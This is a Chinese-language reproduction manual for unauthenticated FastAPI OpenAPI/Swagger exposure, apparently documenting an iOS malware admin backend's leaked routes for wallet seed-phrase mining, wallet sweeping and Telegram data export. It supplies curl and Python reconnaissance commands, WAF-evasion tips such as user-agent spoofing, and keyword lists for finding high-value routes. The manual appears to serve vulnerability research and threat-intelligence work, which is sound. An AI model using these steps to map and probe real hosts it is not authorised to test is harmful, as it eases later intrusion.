# FastAPI 文档面未鉴权 → 全量管理路由泄露（复现手册）

## 0. 前置条件
- 目标 443 可达；**零账号 / 零 Cookie / 零 Token / 零 Authorization / 零 Referer**。
- **必须直连**：`curl --noproxy '*'`（python 用 `requests(trust_env=False)` 或 `urllib` + `ProxyHandler({})`）。走平台/本机代理常被改写或 TLS 断连 → 000/HTML 假阴性。
- 桌面 Chrome UA；串行、间隔 ≥1s，只读 GET。

## 1. 主判据：/openapi.json 匿名可取
```bash
H='https://<TARGET_HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" -D hdr.txt -o openapi.json \
  -w '[%{http_code}] %{content_type} %{size_download}B\n' \
  "$H/openapi.json"
```
命中判据（三选二即可，全中更稳）：
- HTTP **200** + `application/json`；
- 体积约 **200 KB**（本次 200242 B，属大规格规范）；
- JSON 首部含 `"openapi":"3.1.0"`、`info.title`、`info.description`，且 `paths` 数量 **250+**。

本次实测首部：
```json
{"openapi":"3.1.0","info":{"title":"iOS Coruna Admin API","description":"iOS 恶意样本 control channel 数据接收与管理后台","version":"1.0.0"},"paths":{"/log.html":{},"/api/device/register":{}}}
```

## 2. 三个旁证入口（同一文档面，全部零鉴权）
```bash
for p in /docs /redoc /health; do
  curl -sS --noproxy '*' -A "$UA" -o "body$(echo $p | tr / _).txt" \
    -w "$p [%{http_code}] %{content_type} %{size_download}B\n" "$H$p"
done
```
- `/docs` → 200，`<title>... - Swagger UI</title>`（可直接在线调用，等于免费调试台）；
- `/redoc` → 200，`<title>... - ReDoc</title>`；
- `/health` → 200，自述服务名/运行态（用于确认不是普通业务站、也确认路由前缀）。

## 3. 结构化提取（把「作战地图」落成清单）
```bash
python3 - <<'PY'
import json
spec = json.load(open('openapi.json'))
print(spec['info'])
for path, methods in spec['paths'].items():
    for m, op in methods.items():
        desc = (op.get('summary') or '') + ' | ' + (op.get('description') or '')
        print(f"{m.upper():6} {path:60} {desc[:160]}")
PY
```
按关键词二次筛选（本次命中的高价值面）：
```bash
python3 - <<'PY' | grep -Ei 'mining|decrypt|wallet|collect|tdata|ticket|messages|fullparam|terminal|workers|stats|access'
...
PY
```
本次泄露的高价值路由族（换目标时按同义关键词 grep）：
- 钱包助记词/私钥挖掘：`/api/admin/mining/scan-notes`、`/api/admin/mining/scan-images`（批量 OCR 补扫）、`/api/admin/mining/ocr-enabled`、`/api/admin/decrypt`；
- 一键归集：`/api/admin/wallets/collect`、`/api/admin/wallets/collect/progress/{task_id}`、`/api/admin/collect-master-wallet`、`/api/admin/collect-records`；
- 单设备钱包记录：`/api/operations/wallets/device/{uuid}`；
- Telegram 交付物：`/api/operations/tg/accounts/{account_id}/tdata`（tdata 平铺 zip）、`/api/operations/tg/ticket`、`/api/operations/tg/ticket/{dispatch_id}/2fa`；
- 全参/聊天导出：`/api/operations/ws/messages/export`（CSV，上限 10 万行）、`/api/operations/ws/fullparam`、`/api/operations/ws/fullparam/{device_id}/contacts/export`；
- 终端固定令牌/活码：`/api/operations/terminal/token`、`/api/operations/terminal/workers/{worker_uuid}/qr`；
- 渠道/落地页统计：`/api/operations/stats/channels`、`/api/operations/access`（可按 ip_address/entry_domain/channel_code 筛）。

## 4. 边界与阴性对照（必须做，防误报）
同域管理数据接口应被鉴权拦截：
```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}B\n' \
  "$H/api/operations/wallets?current=1&pageSize=1"
# 期望 401 + {"detail":"登录已过期，请重新登录"}
```
本次同域 26 个 `/api/operations/*` 与 `/api/admin/*` 全部 401。**不要把 401 当成利用失败**：本条的价值是结构层泄露（路由/schema/注释），数据读取需另找鉴权缺口。

## 5. 判据 / 证伪 / 常见失败
- **判据**：无任何凭据 `GET /openapi.json` 返回 200 且含完整 `paths` 与中文 `description`；`/docs`、`/redoc`、`/health` 同域匿名 200。
- **证伪**：`/openapi.json` 返回 401/403、302 登录页，或必须携带 Cookie 才可读 → 本条不成立；若仅 `/health` 200 而 openapi 被锁，只算健康检查暴露，不构成本条。
- **常见失败原因**：
  1) 走代理/中间盒 → TLS EOF、000、或返回网关 HTML（加 `--noproxy '*'`，必要时 `-k`）；
  2) Host/SNI 打错，落到默认站点或 404；
  3) 路径大小写/尾斜杠差异（FastAPI 默认 `/openapi.json`，部分改名为 `/api/openapi.json`）；
  4) WAF 按 UA 拦（换桌面 Chrome UA）；
  5) OpenAPI 被 `root_path` 前缀改写（从 `/docs` HTML 里引用的 `url:` 字段反查真实路径）。

## 6. 影响与后续
- 泄露的是接口结构、参数名、内部表名、缓存策略、字段语义与废弃接口说明，**不含业务数据**。
- 价值：把「哪里有助记词、哪里能导出 10 万行聊天、哪里能拿终端固定令牌」全部标注出来，直接降低后续鉴权缺口探测与社工成本；用 `/docs` 的 Swagger UI 可对每个路由做无成本探测（数据面仍应 401）。